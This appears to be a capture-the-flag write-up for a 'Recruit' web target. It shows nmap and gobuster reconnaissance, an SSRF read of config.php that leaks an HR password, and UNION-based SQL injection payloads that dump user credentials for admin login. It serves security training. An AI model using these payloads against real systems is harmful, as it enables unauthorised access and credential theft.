## Recon

Started with an nmap scan of the target:

```
nmap -sV -sC -Pn TARGET_IP
```

Found SSH (22), DNS (53), and an Apache web server (80) running Recruit.

![](screenshot/Pasted%20image%2020261220172801.png)

Ran Gobuster for directory enumeration:

```
gobuster dir -u http://TARGET_IP -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

Found several interesting paths, including `/mail`, `/phpmyadmin`, and `/server-status`.

![](screenshot/Pasted%20image%2020261220180153.png)

Checked the `/mail` path and found this email in `mail.log`, confirming the deployment and hinting that HR login credentials were temporarily stored in a config file:

![](screenshot/Pasted%20image%2020261220180249.png)
## SSRF to Local File Read

The application had an SSRF vulnerability that only accepted local files. Using it, I was able to read `config.php`, which exposed the `HR_PASSWORD` the email had referenced.

![](screenshot/Pasted%20image%2020261220180321.png)

## Privilege Escalation to Admin

After logging in with the leaked HR credentials, the next step was to escalate to an admin account.

### SQL Injection

The search bar was vulnerable to SQL injection:

```
' or '1'='1
```
![](screenshot/Pasted%20image%2020261220180419.png)

This payload returned all records.

Next, confirmed the query returns 4 columns using a UNION-based payload:

```
' UNION SELECT 1,2,3,4-- -
```
![](screenshot/Pasted%20image%2020261220180516.png)

Enumerated the database schema with `information_schema.tables` and found 2 tables. The `users` table was the one of interest, since it likely held staff information:

```
' UNION SELECT 1,2,3,group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()-- -
```
![](screenshot/Pasted%20image%2020261220180513.png)

Enumerated the columns of `users`:

```
' UNION SELECT 1,2,3,group_concat(column_name) FROM information_schema.columns WHERE table_name='users'-- -
```
![](screenshot/Pasted%20image%2020261220180535.png)

We were particularly interested in `username` and `password`.
Dumped both columns:

```
' UNION SELECT 1,2,3,group_concat(username,':',password SEPARATOR '<br>') FROM users-- -
```
![](screenshot/Pasted%20image%2020261220180613.png)

This gave us the admin's credentials.

### Admin Login

Logged in with the admin credentials — and we're in!

![](screenshot/Pasted%20image%2020261220180619.png)
